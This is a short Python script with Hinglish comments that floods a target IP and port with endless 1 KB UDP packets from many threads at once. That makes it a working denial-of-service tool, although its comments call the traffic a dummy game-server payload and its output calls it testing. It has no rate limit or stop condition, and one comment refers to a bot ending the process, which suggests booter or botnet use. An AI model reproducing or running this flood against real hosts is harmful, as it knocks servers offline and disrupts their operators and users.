import socket
import threading
import sys
import time
import os

# Terminal se data read karna (IP, Port, Threads)
if len(sys.argv) < 4:
    sys.exit()

TARGET_IP = sys.argv[1]
TARGET_PORT = int(sys.argv[2])
THREAD_COUNT = int(sys.argv[3])

# Game server ke liye dummy payload (1KB)
# Aap ise badal sakte hain: b"xyz"
PAYLOAD = os.urandom(1024) 

def send_load():
    # UDP Socket setup
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while True:
        try:
            sock.sendto(PAYLOAD, (TARGET_IP, TARGET_PORT))
        except:
            # Agar network block ho jaye toh halka break le
            time.sleep(0.1)

# Multiple threads start karna
print(f"Testing {TARGET_IP} with {THREAD_COUNT} threads...")
threads = []
for i in range(THREAD_COUNT):
    t = threading.Thread(target=send_load)
    t.daemon = True
    t.start()
    threads.append(t)

# Is process ko zinda rakhna jab tak bot ise kill na kare
try:
    while True:
        time.sleep(1)
except KeyboardInterrupt:
    sys.exit()
